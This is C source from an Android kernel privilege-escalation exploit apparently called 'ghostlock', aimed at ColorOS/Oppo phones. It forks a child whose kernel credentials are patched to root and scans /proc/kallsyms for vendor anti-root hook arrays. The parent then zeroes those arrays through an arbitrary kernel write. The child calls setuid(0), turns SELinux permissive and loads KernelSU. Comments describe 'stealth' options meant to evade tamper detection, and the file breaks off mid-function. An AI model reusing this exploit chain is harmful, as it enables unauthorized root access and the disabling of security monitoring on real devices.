#include "common.h"

int root_child_done;
int root_magica_done;
/* Set by install_child_root when the UMH path succeeds: the kernel spawned
 * the root sh asynchronously, so root_child_done/root_uid_after (cred-patch
 * child only) stay 0 — the final verdict must consult this flag instead. */
int umh_root_done;
uint8_t selinux_before = 0xff;
uint8_t selinux_after = 0xff;
uint32_t root_uid_before = 0xffffffff;
uint32_t root_uid_after = 0xffffffff;
uint64_t capable_head_before;
uint64_t capable_head_after;
uint64_t init_tasks_prev;
int setgid_ret = -1;
int setuid_ret = -1;
int setenforce_ret = -1;
int setenforce_errno;
uint64_t current_task_addr;
uint64_t current_cred_addr;
uint64_t current_real_cred_addr;
uint64_t current_cred_security_addr;
uint64_t current_real_cred_security_addr;
uint32_t cred_sid_before = 0xffffffff;
uint32_t cred_sid_after = 0xffffffff;
uint32_t real_cred_sid_before = 0xffffffff;
uint32_t real_cred_sid_after = 0xffffffff;
uint32_t target_cred_osid = SELINUX_KERNEL_SID;
uint32_t target_cred_sid = SELINUX_KERNEL_SID;
uint32_t selinux_cred_blob_off = SELINUX_CRED_BLOB_OFF;
int task_walk_iters;
uint64_t task_walk_last_entry;
uint32_t task_walk_last_pid;
uint32_t task_walk_last_tgid;
uint32_t found_task_pid;
uint32_t found_task_tgid;
char found_task_comm[TASK_COMM_LEN + 1];
pid_t root_child_pid = -1;
int root_ready_pipe[2] = {-1, -1};
struct root_shared *root_shared;

/* Defined below; used by the magica_done decision above it. */
static int ksu_module_present(void);

/*
 * AUDIT H-0d (round 2, 2026-12-05): SIG_IGN cannot interrupt a blocked read(),
 * so the kallsyms "20 s guard" never fired and the child could wedge in D
 * state. A real handler (no SA_RESTART) makes the read return EINTR; the
 * timeout is recorded so the caller can refuse to proceed instead of running
 * setuid(0) with live anti-root hooks.
 */
static volatile sig_atomic_t g_kallsyms_timed_out;

static void kallsyms_alarm_handler(int sig) {
  (void)sig;
  g_kallsyms_timed_out = 1;
}

int spawn_root_child(void) {
  int prot = PROT_READ | PROT_WRITE;
  int flags = MAP_SHARED | MAP_ANONYMOUS;
  /*
   * AUDIT P-4 (round 4, 2026-12-12): these four SYSCHK()s each expand to
   * printf + exit(-1). spawn_root_child() runs ONLY from
   * install_android_root(), which only runs on the UMH-failure fallback — i.e.
   * with *ashmem_misc.fops still the fake table (try_cfi_stage() restores it
   * only after install_android_root returns). Exiting here therefore leaves a
   * dangling file_operations table -> PANIC_ON_OOPS, which is strictly worse
   * than a failed fallback.
   *
   * Round 3 fixed exactly this reasoning for root.c:1248 (the SELinux restore)
   * and missed these four. They now report failure the normal way; the caller
   * already does `if (!spawn_root_child()) return 0;`.
   */
  void *shm = mmap(NULL, sizeof(*root_shared), prot, flags, -1, 0);
  if (shm == MAP_FAILED) {
    pr_warning("root child: mmap(root_shared) failed errno=%d — cannot spawn\n",
               errno);
    fsync(STDERR_FILENO);
    return 0;
  }
  root_shared = shm;
  memset(root_shared, 0, sizeof(*root_shared));
  if (pipe(root_ready_pipe) != 0) {
    pr_warning("root child: pipe(root_ready_pipe) failed errno=%d\n", errno);
    fsync(STDERR_FILENO);
    munmap(root_shared, sizeof(*root_shared));
    root_shared = NULL;
    return 0;
  }

  root_child_pid = fork();
  if (root_child_pid < 0) {
    pr_warning("root child: fork() failed errno=%d — cannot spawn\n", errno);
    fsync(STDERR_FILENO);
    close(root_ready_pipe[0]);
    close(root_ready_pipe[1]);
    root_ready_pipe[0] = root_ready_pipe[1] = -1;
    root_child_pid = -1;
    return 0;
  }
  if (root_child_pid == 0) {
    close(root_ready_pipe[0]);

    prctl(PR_SET_NAME, "ll_root_child");
    char ready = 1;
    /*
     * CHILD. A write failure here means the parent will never see "ready" and
     * will fail the spawn by itself; the child must simply die quietly with
     * _exit (never pr_error's exit(), which would run the parent's atexit
     * handlers in a forked child).
     */
    if (write(root_ready_pipe[1], &ready, sizeof(ready)) !=
        (ssize_t)sizeof(ready)) {
      _exit(3);
    }

    for (int i = 0; i < 20000; i++) {
      if (atomic_load(&root_shared->go)) {
        break;
      }
      usleep(1000);
    }
    if (!atomic_load(&root_shared->go)) {
      _exit(2);
    }

    /* oplus anti-root neutralization (oppo-unhook parity): the child's
     * cred is ALREADY patched to uid 0 by the parent, so kallsyms shows
     * real addresses. Scan for the ColorOS security hook arrays BEFORE
     * setuid(0) — that syscall is what oplus_root_check detects. The
     * parent zeroes the arrays, then we proceed undetected.
     * AUDIT (run148): no oplus symbols in the first 2MB — also dump the
     * FULL kallsyms to /data/local/tmp/ksyms.txt for offline analysis,
     * restore kptr_restrict after the scan, and guard the read with
     * SIGALRM (kallsyms seq_file reads can hang forever). */
    {
      uint64_t pre = 0, post = 0;
      int kf = open("/proc/sys/kernel/kptr_restrict", O_WRONLY | O_CLOEXEC);
      int saved_kptr = 2;
      {
        int kr = open("/proc/sys/kernel/kptr_restrict", O_RDONLY | O_CLOEXEC);
        if (kr >= 0) {
          char kb[16] = {0};
          ssize_t n = read(kr, kb, sizeof(kb) - 1);
          close(kr);
          if (n > 0) {
            saved_kptr = atoi(kb);
          }
        }
      }
      if (kf >= 0) {
        (void)write(kf, "0\n", 2);
        close(kf);
      }
      /*
       * AUDIT H-0d (round 2, 2026-12-05): a SIG_IGN'd SIGALRM does NOT
       * interrupt a blocked read(), so the old "guard" could never fire and a
       * wedged kallsyms seq_file would park this child in D state forever.
       * Install a real handler (no SA_RESTART) so the read returns EINTR.
       */
      struct sigaction sa_old, sa_new;
      memset(&sa_new, 0, sizeof(sa_new));
      sa_new.sa_handler = kallsyms_alarm_handler;
      sigemptyset(&sa_new.sa_mask);
      sa_new.sa_flags = 0; /* no SA_RESTART: we want EINTR */
      sigaction(SIGALRM, &sa_new, &sa_old);
      g_kallsyms_timed_out = 0;
      alarm(20);
      int ksfd = open("/proc/kallsyms", O_RDONLY | O_CLOEXEC);
      /*
       * AUDIT A-11 (round 25, 2026-12-12): this open used to be
       * O_WRONLY|O_CREAT|O_TRUNC with no O_NOFOLLOW, and the writer is this
       * child AFTER its cred has been patched to uid 0 with full caps and
       * after SELinux has been set permissive. /data/local/tmp is a
       * shell:shell 0771 shell_data_file directory, so any shell-uid process
       * could pre-plant /data/local/tmp/ksyms.txt as a symlink and have this
       * root-credentialled write follow it — an arbitrary-file overwrite of up
       * to 8 MB of kallsyms text with SELinux off.
       *
       * umh_root.c's create_script_exclusive() already uses O_EXCL|O_NOFOLLOW
       * for exactly this reason; the kallsyms dump was the one path that did
       * not. Unlink-then-O_EXCL|O_NOFOLLOW closes the symlink vector (a
       * hostile file at the path makes the create fail, after which we simply
       * skip the dump instead of writing into it), and 0600 keeps the
       * kernel-address content out of other processes' reach while it exists.
       * The launcher removes the file at the end of every run.
       */
      unlink("/data/local/tmp/ksyms.txt");
      int dumpfd = open("/data/local/tmp/ksyms.txt",
                        O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW | O_CLOEXEC,
                        0600);
      if (dumpfd >= 0) {
        /* O_EXCL|O_NOFOLLOW guarantee we created it, but verify anyway: we
         * hold the fd (not the path), so fstat cannot be raced. The child's
         * cred has already been patched (uid==0 and fsuid==0 — see
         * patch_cred_identity's 32-byte write at CRED_UID_OFF), so the file we
         * created must be root-owned. */
        struct stat dst;
        memset(&dst, 0, sizeof(dst));
        if (fstat(dumpfd, &dst) != 0) {
          pr_warning("root child: kallsyms dump fstat failed errno=%d — "
                     "skipping dump\n", errno);
          close(dumpfd);
          dumpfd = -1;
        } else if (!S_ISREG(dst.st_mode) || dst.st_uid != 0) {
          pr_warning("root child: refusing kallsyms dump target "
                     "(mode=%06o uid=%u)\n",
                     (unsigned)dst.st_mode, (unsigned)dst.st_uid);
          close(dumpfd);
          dumpfd = -1;
          unlink("/data/local/tmp/ksyms.txt");
        }
      }
      if (ksfd >= 0) {
        /* 8MB cap: oplus hook arrays live in .data (later in the seq_file;
         * 2MB only covers core text — run149 missed them). */
        size_t cap = 8u << 20;
        char *kbuf = malloc(cap);
        if (kbuf) {
          size_t klen = 0;
          while (klen < cap) {
            ssize_t n = read(ksfd, kbuf + klen, cap - klen);
            if (n <= 0) {
              break;
            }
            klen += (size_t)n;
          }
          if (dumpfd >= 0) {
            (void)write(dumpfd, kbuf, klen);
          }
          char *p = kbuf;
          char *end = kbuf + klen;
          while (p < end) {
            char *nl = memchr(p, '\n', (size_t)(end - p));
            if (!nl) {
              break;
            }
            *nl = '\0';
            if (strstr(p, "oplus_pre_hook_array")) {
              pre = strtoull(p, NULL, 16);
            } else if (strstr(p, "oplus_post_hook_array")) {
              post = strtoull(p, NULL, 16);
            } else if (strstr(p, "oplus_") || strstr(p, "root_check") ||
                       strstr(p, "security_guard") || strstr(p, " anti")) {
              pr_info("child oplus sym: %s\n", p);
              fsync(STDERR_FILENO);
            }
            p = nl + 1;
          }
          free(kbuf);
        }
        close(ksfd);
      }
      if (dumpfd >= 0) {
        close(dumpfd);
      }
      alarm(0);
      sigaction(SIGALRM, &sa_old, NULL);
      /* restore kptr_restrict (tamper surface otherwise) */
      {
        char kb[8];
        int len = snprintf(kb, sizeof(kb), "%d\n", saved_kptr);
        int kw = open("/proc/sys/kernel/kptr_restrict", O_WRONLY | O_CLOEXEC);
        if (kw >= 0) {
          (void)write(kw, kb, (size_t)len);
          close(kw);
        }
      }
      pr_info("child oplus hooks pre=%016llx post=%016llx\n",
              (unsigned long long)pre, (unsigned long long)post);
      fsync(STDERR_FILENO);
      root_shared->hooks_pre_addr = pre;
      root_shared->hooks_post_addr = post;
      atomic_store(&root_shared->hooks_ready, 1);
      for (int i = 0; i < 10000; i++) {
        if (atomic_load(&root_shared->hooks_zeroed)) {
          break;
        }
        usleep(1000);
      }
      pr_info("child hooks zeroed=%d (proceeding to setuid)\n",
              atomic_load(&root_shared->hooks_zeroed));
      fsync(STDERR_FILENO);
    }

    struct root_report report;
    memset(&report, 0, sizeof(report));
    report.uid_before = getuid();
    errno = 0;
    report.setgid_ret = setgid(0);
    report.setgid_errno = errno;
    errno = 0;
    report.setuid_ret = setuid(0);
    report.setuid_errno = errno;
    report.uid_after = getuid();
    report.gid_after = getgid();
    report.euid_after = geteuid();
    report.egid_after = getegid();
    int enforce_fd = -1;
    char *keep_enf = getenv("GHOSTLOCK_KEEP_ENFORCING");
    if (!keep_enf || keep_enf[0] != '1') {
      /* default: drop to permissive while the child works (init sid may
       * not cover every op). GHOSTLOCK_KEEP_ENFORCING=1 experiments with
       * staying enforcing — the least-detectable mode if the chain holds. */
      enforce_fd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
    }
    if (keep_enf && keep_enf[0] == '1') {
      report.setenforce_ret = 0; /* skipped by request */
      report.setenforce_errno = 0;
    }
    if (enforce_fd >= 0) {
      ssize_t wrote = write(enforce_fd, "0", 1);
      report.setenforce_ret = wrote == 1 ? 0 : -1;
      report.setenforce_errno = wrote == 1 ? 0 : errno;
      close(enforce_fd);
    } else if (!keep_enf || keep_enf[0] != '1') {
      report.setenforce_ret = -1;
      report.setenforce_errno = errno;
    }
    report.su_daemon_pid = -1;
    /* Stealth defaults (run114 aftermath): every filesystem/property
     * artifact we leave behind is a ColorOS tamper-detection signal
     * (ro.debuggable=1 -> security reboot ~20min later; apex su write;
     * wallpaper overwrite). Root access comes from the KSU kernel module
     * + the preinstalled /system/bin/su — the embedded copies are pure
     * detection surface. Opt in per feature:
     *   GHOSTLOCK_EMBED_SU=1   embedded su binary + daemon
     *   GHOSTLOCK_WALLPAPER=1  wallpaper overwrite */
    char *want_su = getenv("GHOSTLOCK_EMBED_SU");
    char *want_wp = getenv("GHOSTLOCK_WALLPAPER");
    if (report.setgid_ret == 0 && report.setuid_ret == 0) {
      if (want_su && want_su[0] == '1') {
        errno = 0;
        report.su_install_ret = install_embedded_su(&report.su_daemon_pid);
        report.su_install_errno = errno;
      } else {
        report.su_install_ret = 0;
        report.su_install_errno = 0;
      }
      if (want_wp && want_wp[0] == '1') {
        errno = 0;
        report.wallpaper_ret = install_embedded_wallpaper();
        report.wallpaper_errno = errno;
      } else {
        report.wallpaper_ret = 0;
        report.wallpaper_errno = 0;
      }
    } else {
      report.su_install_ret = 0;
      report.su_install_errno = EPERM;
      report.wallpaper_ret = 0;
      report.wallpaper_errno = EPERM;
    }
    /*
     * Magica jailbreak stages run HERE, in the full-root child (this is
     * the upstream architecture: a root process does the late-load
     * bootstrap). setuid(0) succeeded → this process is real root with
     * kernel-sid cred, and by the time the go-signal is given the parent
     * has already written selinux_state.enforcing=0. Stages:
     *   enable_adb_root  → ro.debuggable=1 / ro.adb.secure=0 + adbd root
     *   try_load         → kernelsu.ko (if present)
     *   soft_reboot      → kill zygote/system_server (ColorOS watchdog)
     * GHOSTLOCK_MAGICA_SOFT_REBOOT=0 skips the soft reboot.
     */
    {
      char *magica = getenv("GHOSTLOCK_MAGICA");
      if (magica && magica[0] == '1') {
        pr_info("root child: Magica jailbreak mode (running as uid=%d)\n",
                getuid());
        fsync(STDERR_FILENO);
        /* adb-root bootstrap (ro.debuggable etc.) is OFF by default now:
         * it was the loudest ColorOS tamper signal in the run114 window
         * (direct property-area write, readable by any daemon until the
         * next boot). KSU + /system/bin/su already provide root shells.
         * Opt back in with GHOSTLOCK_MAGICA_ADB=1. */
        char *want_adb = getenv("GHOSTLOCK_MAGICA_ADB");
        if (want_adb && want_adb[0] == '1') {
          uint16_t port = 5555;
          char *port_str = getenv("GHOSTLOCK_MAGICA_PORT");
          if (port_str && port_str[0]) {
            int p = atoi(port_str);
            if (p > 0 && p <= 65535) {
              port = (uint16_t)p;
            }
          }
          /*
           * AUDIT H (2026-12-05): adb-root leaves ro.debuggable=1 /
           * ro.adb.secure=0 and a world-readable property area behind, which
           * root.c's own comment calls the loudest ColorOS tamper signal.
           * magica_post_cleanup() existed but was never called — schedule it
           * now (it restores the two props and restarts adbd) unless the
           * operator explicitly wants adb-root to persist.
           */
          int adb_ok = magica_enable_adb_root(port);
          pr_info("root child: adb-root result=%d port=%u\n", adb_ok, port);
          fsync(STDERR_FILENO);
          {
            char *keep = getenv("GHOSTLOCK_KEEP_ADB_ROOT");
            report.adb_root_cleaned = 0;
            if (keep && keep[0] == '1') {
              pr_warning("root child: GHOSTLOCK_KEEP_ADB_ROOT=1 — leaving "
                         "ro.debuggable=1 / ro.adb.secure=0 in place\n");
            } else if (magica_post_cleanup()) {
              report.adb_root_cleaned = 1;
              pr_info("root child: adb-root props restored (post cleanup)\n");
            } else {
              pr_warning("root child: adb-root post cleanup FAILED — "
                         "ro.debuggable may stay 1\n");
            }
            fsync(STDERR_FILENO);
          }
        } else {
          pr_info("root child: adb-root skipped (stealth default; "
                  "GHOSTLOCK_MAGICA_ADB=1 to enable)\n");
          fsync(STDERR_FILENO);
        }
        /* a.so parity: exec libksud.so "late-load" (module load + the
         * persistent ksud daemon that survives the framework restart and
         * is what a.so relies on so the zygote kill does not hard reboot).
         * Requires libksud.so (KSU_LIBKSUD_PATH or a KSU manager app under
         * /data/app). Fall back to direct init_module of a local
         * kernelsu.ko if libksud.so is not present. */
        int ko_result = -1;
        int ko_ok = magica_install_kernelsu_aso(&ko_result);
        if (!ko_ok) {
          pr_info("root child: libksud.so late-load unavailable (result=%d); "
                  "falling back to direct kernelsu.ko init_module\n",
                  ko_result);
          fsync(STDERR_FILENO);
          ko_ok = magica_try_load();
        }
        pr_info("root child: kernelsu load result=%d\n", ko_ok);
        fsync(STDERR_FILENO);
        /* JoinChang ghostlock parity: "su -c load_policy (fix SELinux
         * policycap)". Reload the precompiled sepolicy AFTER KSU
         * late-load so the restarted framework spawns apps against a
         * clean policy (app-crash fix). KSU's LSM hooks survive the
         * reload (kernel hooks, not policy rules). */
        if (ko_ok) {
          int lp_ok = magica_load_policy();
          pr_info("root child: load_policy result=%d\n", lp_ok);
          fsync(STDERR_FILENO);
        }
        /* SOFT REBOOT REORDERED (run114 app-crash fix): the zygote kill
         * used to happen right here while misc.fops was still fake —
         * every app the restarting framework spawned opened ashmem
         * through the hook table and crashed. The child now parks on
         * soft_reboot_go (shared memory) and only kills zygote after
         * the parent restored + verified the real fops in
         * try_cfi_stage. */
        /* SOFT REBOOT NOW OPT-IN ONLY. run116 evidence: killing zygote
         * on this ColorOS build escalates to a FULL kernel reboot within
         * ~45s (uptime reset observed), which unloads the KSU module and
         * defeats the whole point. run115 evidence: with all artifacts
         * cleaned (props untouched, kptr restored, .ko unlinked, adbd
         * alive) the device stays stable 55+ min with KSU loaded and NO
         * zygote kill — the tamper watchdog that rebooted run114 was
         * artifact-driven, not timer-driven. Enable explicitly with
         * GHOSTLOCK_MAGICA_SOFT_REBOOT=1 (parked until fops restore). */
        char *soft_rb = getenv("GHOSTLOCK_MAGICA_SOFT_REBOOT");
        if (soft_rb && soft_rb[0] == '1') {
          pr_info("root child: parked for soft reboot (fires after fops "
                  "restore)\n");
          fsync(STDERR_FILENO);
          /* AUDIT H-7: same weak-signal fix as the non-parked path. */
          {
            int ksu_live = ksu_module_present();
            report.magica_done = (ko_ok && ksu_live) ? 1 : 0;
            pr_info("root child: (parked) ksu load result=%d "
                    "/proc/modules=%d magica_done=%d\n", ko_ok, ksu_live,
                    report.magica_done);
            fsync(STDERR_FILENO);
          }
          root_shared->report = report;
          atomic_store(&root_shared->done, 1);
          for (int i = 0; i < 120000; i++) {
            if (atomic_load(&root_shared->soft_reboot_go)) {
              break;
            }
            usleep(1000);
          }
          if (atomic_load(&root_shared->soft_reboot_go)) {
            pr_info("root child: soft reboot now (fops restored; "
                    "watchdog dodge)\n");
            fsync(STDERR_FILENO);
            /* a.so parity: drop to permissive immediately before the kill
             * so the respawned framework starts clean. ColorOS init
             * restores enforcing after the framework restart. */
            {
              int efd2 = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
              if (efd2 >= 0) {
                (void)write(efd2, "0", 1);
                close(efd2);
              }
            }
            magica_soft_reboot();
            _exit(0);
          }
          pr_warning("root child: soft reboot signal timeout — exiting "
                     "without zygote kill\n");
          fsync(STDERR_FILENO);
          _exit(0);
        }
        pr_info("root child: soft reboot skipped (default off; "
                "GHOSTLOCK_MAGICA_SOFT_REBOOT=1 to enable)\n");
        fsync(STDERR_FILENO);
        /*
         * AUDIT H-7 (2026-12-05): magica_done used to be set unconditionally,
         * so main.c printed "ROOT 成功" even when the KernelSU module never
         * loaded. Bind it to the actual load result AND re-verify from
         * /proc/modules, which is the authoritative signal (the whole point
         * of the 2026-12-05 KSU-load fix in handoff §11.8).
         */
        {
          int ksu_live = ksu_module_present();
          report.magica_done = (ko_ok && ksu_live) ? 1 : 0;
          pr_info("root child: ksu load result=%d /proc/modules=%d "
                  "magica_done=%d\n", ko_ok, ksu_live, report.magica_done);
          fsync(STDERR_FILENO);
          if (ko_ok && !ksu_live) {
            pr_warning("root child: init_module reported success but "
                       "/proc/modules has no kernelsu — NOT counting as root\n");
            fsync(STDERR_FILENO);
          }
        }
      }
    }
    root_shared->report = report;
    atomic_store(&root_shared->done, 1);
    _exit(report.uid_after == 0 ? 0 : 1);
  }

  close(root_ready_pipe[1]);

  char ready;
  ssize_t got = read(root_ready_pipe[0], &ready, sizeof(ready));
  return got == (ssize_t)sizeof(ready);
}

/*
 * AUDIT H-7 (2026-12-05): authoritative check that the KernelSU module is
 * actually live. `init_module() == 0` only means "some module was accepted";
 * handoff §11.8 documents a whole run where the load was skipped silently
 * while the exploit printed 【7/7 获取ROOT】成功. /proc/modules is the signal
 * the operator discipline already trusts.
 */
static int ksu_module_present(void) {
  /*
   * AUDIT H-4 (round 2, 2026-12-05): this used to read /proc/modules ONCE into
   * an 8 KiB buffer. seq_file caps a read at the requested size, and this SKU
   * exposes ~50 KiB of modules, so a live kernelsu that sorted past the first
   * chunk read as "no module" → magica_done=0 → the exploit printed ROOT 失败
   * on a working run. Stream the whole file instead.
   */
  return proc_modules_has("kernelsu");
}

/*
 * AUDIT C-4 (2026-12-05): validate an oplus hook-array slot before zeroing
 * it. The address comes from a /proc/kallsyms text scan performed by the
 * child, so treat it as untrusted:
 *   - must be a kernel pointer inside the (KASLR-resolved) image span,
 *   - must be 16-byte aligned (the array stride),
 *   - kaslr must be resolved, otherwise the span test is meaningless.
 * A wrong address here zeroes 8 bytes of arbitrary kernel .data and the
 * kernel panics on oops.
 */
static int hook_slot_is_writable(uintptr_t slot) {
  if (!kaslr_done || kaslr_base == 0) {
    return 0;
  }
  if (!is_kernel_ptr(slot) || (slot & 0xf) != 0) {
    return 0;
  }
  if (slot < kaslr_base || slot >= kaslr_base + SG_KIMAGE_SPAN) {
    return 0;
  }
  return 1;
}

int collect_root_child(int fd) {
  if (!root_shared) {
    return 0;
  }
  atomic_store(&root_shared->go, 1);

  /* oplus anti-root neutralization (oppo-unhook parity): the child scans
   * kallsyms BEFORE its setuid(0) and stores the hook-array addresses.
   * Zero the function pointers (8B @ 16B stride × 16 entries) so the
   * ColorOS security module no longer intercepts — no watchdog reboot, no
   * newly-spawned-app kills. Hook arrays live in kernel image .data:
   * configfs write, NOT pipe (pipe on image pages panics on PKJ110). */
  for (int i = 0; i < 10000; i++) {
    if (atomic_load(&root_shared->hooks_ready)) {
      break;
    }
    usleep(1000);
  }
  /* AUDIT H-0d (round 2): function-scope so the final hooks_zeroed decision
   * (below the if/else) can require BOTH arrays fully cleared. */
  int pre_zeroed = 0;
  int post_zeroed = 0;
  if (atomic_load(&root_shared->hooks_ready)) {
    uint64_t zero = 0;
    uint64_t verify = 0;
    int zeroed = 0;
    /* AUDIT: 8 entries (oppo-unhook default entry_cnt), NOT 16 — zeroing
     * beyond the array corrupts adjacent kernel .data. */
    /*
     * AUDIT C-4 (2026-12-05): these addresses come from a text scan of
     * /proc/kallsyms in the child and were used with NO validation. Zeroing
     * 8 x 16 bytes at a wrong address destroys 128 bytes of kernel .data and
     * panics on oops. Validate address class, 16-byte alignment and image
     * span before every slot, and read back each write.
     */
    if (root_shared->hooks_pre_addr) {
      for (int e = 0; e < 8; e++) {
        uintptr_t slot =
            (uintptr_t)root_shared->hooks_pre_addr + (uintptr_t)(e * 16);
        if (!hook_slot_is_writable(slot)) {
          pr_warning("root oplus pre-hook slot %d rejected @ %016llx "
                     "(bad class/align/span) — aborting zeroing\n",
                     e, (unsigned long long)slot);
          fsync(STDERR_FILENO);
          break;
        }
        if (configfs_write_once(fd, slot, &zero, sizeof(zero)) ==
                (ssize_t)sizeof(zero) &&
            configfs_read_once(fd, slot, &verify, sizeof(verify)) ==
                (ssize_t)sizeof(verify) &&
            verify == 0) {
          zeroed++;
        } else {
          pr_warning("root oplus pre-hook slot %d write/readback failed "
                     "@ %016llx\n", e, (unsigned long long)slot);
          fsync(STDERR_FILENO);
        }
      }
      pr_info("root oplus pre-hook zeroed %d/8 @ %016llx\n", zeroed,
              (unsigned long long)root_shared->hooks_pre_addr);
      fsync(STDERR_FILENO);
      pre_zeroed = zeroed;
      if (zeroed != 8) {
        pr_warning("root oplus pre-hook neutralization INCOMPLETE (%d/8)\n",
                   zeroed);
        fsync(STDERR_FILENO);
      }
    }
    zeroed = 0;
    if (root_shared->hooks_post_addr) {
      for (int e = 0; e < 8; e++) {
        uintptr_t slot =
            (uintptr_t)root_shared->hooks_post_addr + (uintptr_t)(e * 16);
        if (!hook_slot_is_writable(slot)) {
          pr_warning("root oplus post-hook slot %d rejected @ %016llx "
                     "(bad class/align/span) — aborting zeroing\n",
                     e, (unsigned long long)slot);
          fsync(STDERR_FILENO);
          break;
        }
        if (configfs_write_once(fd, slot, &zero, sizeof(zero)) ==
                (ssize_t)sizeof(zero) &&
            configfs_read_once(fd, slot, &verify, sizeof(verify)) ==
                (ssize_t)sizeof(verify) &&
            verify == 0) {
          zeroed++;
        } else {
          pr_warning("root oplus post-hook slot %d write/readback failed "
                     "@ %016llx\n", e, (unsigned long long)slot);
          fsync(STDERR_FILENO);
        }
      }
      pr_info("root oplus post-hook zeroed %d/8 @ %016llx\n", zeroed,
              (unsigned long long)root_shared->hooks_post_addr);
      fsync(STDERR_FILENO);
      post_zeroed = zeroed;
      if (zeroed != 8) {
        pr_warning("root oplus post-hook neutralization INCOMPLETE (%d/8)\n",
                   zeroed);
        fsync(STDERR_FILENO);
      }
    }
  } else {
    pr_warning("root child kallsyms scan timeout — proceeding WITHOUT "
               "oplus hook zeroing (tamper detection may fire)\n");
    fsync(STDERR_FILENO);
  }
  /*
   * AUDIT H-0d (round 2, 2026-12-05): this used to be an unconditional
   * `atomic_store(&root_shared->hooks_zeroed, 1)`, so the child went on to
   * setuid(0) with every anti-root kprobe still live in two cases: the scan
   * timed out, and the scan completed but found neither symbol (pre==post==0,
   * both zeroing blocks skipped, not even a warning). Only report "zeroed"
   * when we actually verified every slot of every array we found.
   */
  {
    int all_ok = 0;
    if (atomic_load(&root_shared->hooks_ready) && !g_kallsyms_timed_out) {
      int want = 0, got = 0;
      if (root_shared->hooks_pre_addr) {
        want += 8;
        got += pre_zeroed;
      }
      if (root_shared->hooks_post_addr) {
        want += 8;
        got += post_zeroed;
      }
      all_ok = (want > 0 && got == want);
      if (want == 0) {
        pr_warning("root child: neither oplus hook array was located — "
                   "tamper detection may fire\n");
        fsync(STDERR_FILENO);
      } else if (got != want) {
        pr_warning("root child: oplus hooks only %d/%d zeroed — tamper "
                   "detection may fire\n", got, want);
        fsync(STDERR_FILENO);
      }
    }
    atomic_store(&root_shared->hooks_zeroed, all_ok ? 1 : 0);
  }

  /*
   * AUDIT A-12 (round 25, 2026-12-12): the child may run the Magica stages,
   * and those are legitimately slower than the old 20 s ceiling:
   *   magica_install_kernelsu_aso probe loop : 60 x 500 ms = 30 s
   *   magica_try_load confirmation loop      : 60 x 100 ms ~=  6 s
   *   adb-root props / prop-area chmod       :             ~1-2 s
   * i.e. ~36-38 s worst case. Waiting only 20 s made the parent declare
   * "ROOT failed" while the child was still working, then leave an orphaned
   * root child running (and, with GHOSTLOCK_MAGICA_SOFT_REBOOT=1, additionally
   * block in waitpid() for up to another 120 s).
   *
   * The budget must also fit the launcher: start.sh kills at 115 s, and the
   * slide stage plus the FOPS route consume most of it before we get here, so
   * this cannot simply be raised to cover the absolute worst case. 45 s covers
   * the 36 s stage ceiling with margin while staying inside a run that reached
   * this point; if it still times out we now kill the child instead of
   * leaking it (see below).
   */
  for (int i = 0; i < 45000; i++) {
    if (atomic_load(&root_shared->done)) {
      break;
    }
    usleep(1000);
  }
  if (!atomic_load(&root_shared->done)) {
    /*
     * AUDIT A-12: do not leave a root-credentialled child behind after
     * declaring failure — it may later load KSU / flip props / (with
     * SOFT_REBOOT) kill zygote, all after the parent has restored misc.fops
     * and reported failure. Kill and reap it.
     */
    if (root_child_pid > 0) {
      pr_warning("root child: still running after 45s — killing pid=%d "
                 "(reporting failure)\n", (int)root_child_pid);
      fsync(STDERR_FILENO);
      if (kill(root_child_pid, SIGKILL) != 0 && errno != ESRCH) {
        pr_warning("root child: kill(%d) failed errno=%d\n",
                   (int)root_child_pid, errno);
      }
      while (waitpid(root_child_pid, NULL, 0) < 0 && errno == EINTR) {
        /* retry */
      }
    }
    return 0;
  }

  struct root_report report = root_shared->report;
  root_uid_after = report.uid_after;
  root_magica_done = report.magica_done;
  setgid_ret = report.setgid_ret;
  setuid_ret = report.setuid_ret;
  setenforce_ret = report.setenforce_ret;
  setenforce_errno = report.setenforce_errno;
  /* Only an EXPLICIT GHOSTLOCK_MAGICA_SOFT_REBOOT=1 parks the child (it
   * waits for soft_reboot_go after the fops restore). Default (unset or
   * 0): child exits normally — waitpid here; fire_magica_soft_reboot()
   * then no-ops. */
  char *soft_rb = getenv("GHOSTLOCK_MAGICA_SOFT_REBOOT");
  int magica_parked = report.magica_done && soft_rb && soft_rb[0] == '1' &&
                      root_child_pid > 0;
  if (!magica_parked && root_child_pid > 0) {
    waitpid(root_child_pid, NULL, 0);
  }
  return report.uid_after == 0 && report.euid_after == 0 &&
         report.gid_after == 0 && report.egid_after == 0;
}

/* Fire the deferred zygote soft reboot — call ONLY after try_cfi_stage
 * restored and verified the real misc.fops (cfi_stage_done or its fail
 * path ran). Returns 1 if the signal was sent. */
int fire_magica_soft_reboot(void) {
  if (!root_shared || root_child_pid <= 0) {
    return 0;
  }
  char *soft_rb = getenv("GHOSTLOCK_MAGICA_SOFT_REBOOT");
  if (!soft_rb || soft_rb[0] != '1') {
    return 0; /* default off — no parked child to signal */
  }
  if (!root_shared->report.magica_done ||
      !atomic_load(&root_shared->done)) {
    return 0;
  }
  atomic_store(&root_shared->soft_reboot_go, 1);
  waitpid(root_child_pid, NULL, 0);
  root_child_pid = 0;
  return 1;
}

uint64_t find_task_by_tgid(int fd, uint32_t want_tgid) {
  uint64_t head = data_addr(INIT_TASK_TASKS);
  uint64_t canonical_head = canon_addr(INIT_TASK_TASKS);
  /* head/init_task are .data pages: configfs read (pipe read of image
   * pages fails). Other tasks are slab: pipe read (configfs read of slab
   * panics HARDENED_USERCOPY). */
  uint64_t init_task_p0 = data_addr(INIT_TASK);
  uint64_t entry = kernel_read64(fd, head);
  task_walk_iters = 0;
  task_walk_last_entry = 0;
  task_walk_last_pid = 0;
  task_walk_last_tgid = 0;

  for (int i = 0; i < 4096; i++) {
    task_walk_iters = i + 1;
    task_walk_last_entry = entry;
    if (entry == canonical_head || entry == head) {
      break;
    }
    if (!is_direct_ptr(entry)) {
      break;
    }

    uint64_t task = entry - TASK_TASKS_OFF;
    /* is_init must match the LIST NODE address: the walk yields
     * init_task.tasks in canonical form and INIT_TASK_TASKS is the
     * verified symbol (INIT_TASK base itself drifted — run89/90 compared
     * task vs canon_addr(INIT_TASK) and never matched, so init went down
     * the pipe path on a .data page → panic). The first list entry is
     * always init itself, so i==0 is a hard fallback. */
    int is_init = (i == 0) || (entry == canonical_head) ||
